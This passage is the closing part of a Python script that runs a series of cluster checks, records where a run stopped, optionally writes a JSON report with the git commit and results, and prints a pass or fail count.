        for name, value in facts.items():
            print(f"{name}: {value}")
        check.nothing_there()
        failed = ""
        try:
            check.run()
        except Exception as exc:  # the report says where it stopped
            failed = f"{type(exc).__name__}: {exc}"
            print(f"\nSTOPPED: {failed}", flush=True)
        finally:
            if not args.keep:
                check.clean_up()
    bad = [c["check"] for c in check.checks if not c["passed"]]
    passed = not bad and not failed
    if args.report:
        commit = subprocess.run(
            ["git", "rev-parse", "HEAD"], cwd=ROOT, capture_output=True, text=True
        ).stdout.strip()
        report = {
            "result": "PASSED" if passed else "FAILED",
            "at": datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "commit": commit,
            "cluster": facts,
            "checks": check.checks,
            "notes": check.limits,
            "stopped": failed,
        }
        args.report.write_text(json.dumps(report, indent=2) + "\n")
        print(f"\nThe report is in {args.report}")
    good = len(check.checks) - len(bad)
    print(f"\n{'PASSED' if passed else 'FAILED'}: {good} of {len(check.checks)} checks")
    for text in check.limits:
        print(f"  note: {text}")
    return 0 if passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
